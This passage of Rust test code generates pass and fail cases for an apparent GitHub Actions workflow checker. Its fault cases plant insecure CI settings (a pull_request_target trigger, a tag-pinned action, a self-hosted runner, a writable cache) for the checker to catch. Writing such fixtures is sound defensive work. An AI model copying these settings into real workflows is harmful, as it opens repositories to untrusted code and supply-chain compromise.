        cases.honest(&format!("a script with {name}"), move |f| f.swap(FILE, VERIFY, &format!("          {line}\n{VERIFY}")));
    }
    for sign in ["|-", ">", ">-"] {
        cases.honest(&format!("a script after {sign}"), move |f| f.swap(FILE, "        run: |\n", &format!("        run: {sign}\n")));
    }
    for name in ["merge.yml", "nightly.yml"] {
        cases.honest(&format!("our own {name}"), move |f| f.write(FILE, &ours(name)?));
    }
    for (name, from, to) in [
        ("a start every hour", START, "on:\n  schedule:\n    - cron: '0 * * * *'\n  workflow_dispatch:\n"),
        ("a start each quarter of an hour", START, "on:\n  schedule:\n    - cron: \"*/15 * * * *\"\n    - cron: '* 3 * * *'\n  workflow_dispatch:\n"),
        ("a start each night without quotes", START, "on:\n  schedule:\n    - cron: 17 3 * * *\n  workflow_dispatch:\n"),
        ("patterns for branches", START, "on:\n  push:\n    branches:\n      - '*'\n      - \"**\"\n    paths:\n      - '**.md'\n  workflow_dispatch:\n"),
        ("a question about its input", "The commit that was reviewed", "Which commit was reviewed? All 40 digits, please"),
        ("a question as the name of a step", "      - name: Verify\n", "      - name: Does it hold? And for how long?\n"),
        ("a script on one line that asks for a code", STEP, "      - run: ls *.md; echo $?\n"),
        ("a remark with these signs", "permissions: {}\n", "# *name : and ? name aren't allowed here\npermissions: {}\n"),
    ] {
        cases.honest(&format!("a file with {name}"), move |f| f.swap(FILE, from, to));
    }
}

/// The same for a commit that isn't checked out.
fn commits(cases: &mut Cases) {
    cases.by_commit();
    let change = |from: &'static str, to: &'static str| move |f: &Folder| -> Planted { f.swap(FILE, from, to) };
    for (name, from, to) in [
        ("a machine of ours", "runs-on: macos-15", "runs-on: mac-mini"),
        ("a start for strangers", START, "on:\n  pull_request_target:\n  workflow_dispatch:\n"),
        ("a step with a tag", "@89abcdef0123456789abcdef0123456789abcdef", "@v5"),
        ("a cache", "cache-mode: none", "cache-mode: write"),
    ] {
        cases.fault(&format!("a commit with {name}"), &[FILE], change(from, to));
    }
    cases.honest("a commit with another name of the workflow", change("name: Check", "name: Check it all"));
    cases.honest("a commit that closes the open door of main", |f| {
        f.write(FILE, &HONEST.replace("runs-on: macos-15", "runs-on: mac-mini"))?;
        f.becomes_main()?;
        f.write(FILE, HONEST)
    });
}
